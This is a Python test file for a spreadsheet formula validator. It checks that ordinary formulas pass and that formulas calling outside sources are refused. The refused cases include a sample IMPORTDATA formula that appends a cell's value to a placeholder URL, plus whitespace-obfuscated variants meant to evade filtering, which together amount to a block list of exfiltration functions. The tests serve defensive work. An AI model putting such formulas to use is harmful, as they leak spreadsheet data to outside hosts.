from app.formulas import problem


def test_ordinary_formulas_are_allowed():
    for ok in ("=SUM(A1:A9)+1", "=if(a1>0, vlookup(a1,'Other tab'!A:B,2,false), \"\")", '="IMPORTDATA(x)"',
               "='IMPORTXML( tab'!A1", "=ARRAYFORMULA(IFERROR(A2:A*B2:B))", "=ERROR.TYPE(A1)", "=LET(x, 2, x*3)",
               '=QUERY(A1:C, "select A where B > 1")', "=LAMBDA(x, x+1)(2)"):
        assert problem(ok) is None, ok


def test_anything_reaching_outside_or_unknown_is_refused():
    for bad in ('=IMPORTRANGE("id","A1")', '=importdata("http://x/?d="&A1)', "=IMPORTXML(A1,B1)", "=IMPORTHTML(A1,B1,1)",
                "=IMPORTFEED(A1)", "=IMAGE(A1)", "=HYPERLINK(A1)", '=GOOGLEFINANCE("X")', '=GOOGLETRANSLATE(A1)',
                '=AI("x", A1)', "=SUM(IMAGE (A1))", "=MY_NAMED_FUNCTION(A1)", "=1+\nIMPORTDATA\t(A1)", '="unclosed'):
        assert problem(bad), bad
